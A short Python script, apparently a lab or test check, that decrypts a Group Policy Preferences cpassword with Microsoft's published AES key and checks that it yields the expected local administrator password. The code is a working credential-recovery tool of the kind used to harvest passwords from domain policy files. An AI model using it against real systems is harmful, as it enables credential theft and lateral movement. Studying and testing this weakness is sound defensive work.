#!/usr/bin/env python3
import base64
import sys

from Cryptodome.Cipher import AES

CPASSWORD = "PCXrmCkYWyRRx3bf+zqEydW9/trbFToMDx6fAvmeCDw"

# MS-GPPREF published AES-256 key for Group Policy Preferences cpassword.
KEY = bytes.fromhex(
    "4e9906e8fcb66cc9faf49310620ffee8"
    "f496e806cc057990209b09a433b66c1b"
)


def decrypt_cpassword(cpassword: str) -> str:
    raw = cpassword.strip()
    raw += "=" * ((4 - len(raw) % 4) % 4)
    ciphertext = base64.b64decode(raw)
    plaintext = AES.new(KEY, AES.MODE_CBC, iv=b"\x00" * 16).decrypt(ciphertext)
    # GPP cpassword plaintext is UTF-16LE with PKCS#7 padding.
    pad = plaintext[-1]
    if pad < 1 or pad > 16:
        raise ValueError(f"bad padding byte {pad}")
    plaintext = plaintext[:-pad]
    return plaintext.decode("utf-16le")


def main():
    nonce = sys.argv[1] if len(sys.argv) > 1 else "NO_NONCE"
    password = decrypt_cpassword(CPASSWORD)
    print(f"nonce={nonce}")
    print(f"cpassword={CPASSWORD}")
    print(f"decrypted_password={password}")
    if password != "LocalRoot!":
        raise SystemExit("unexpected password")


if __name__ == "__main__":
    main()
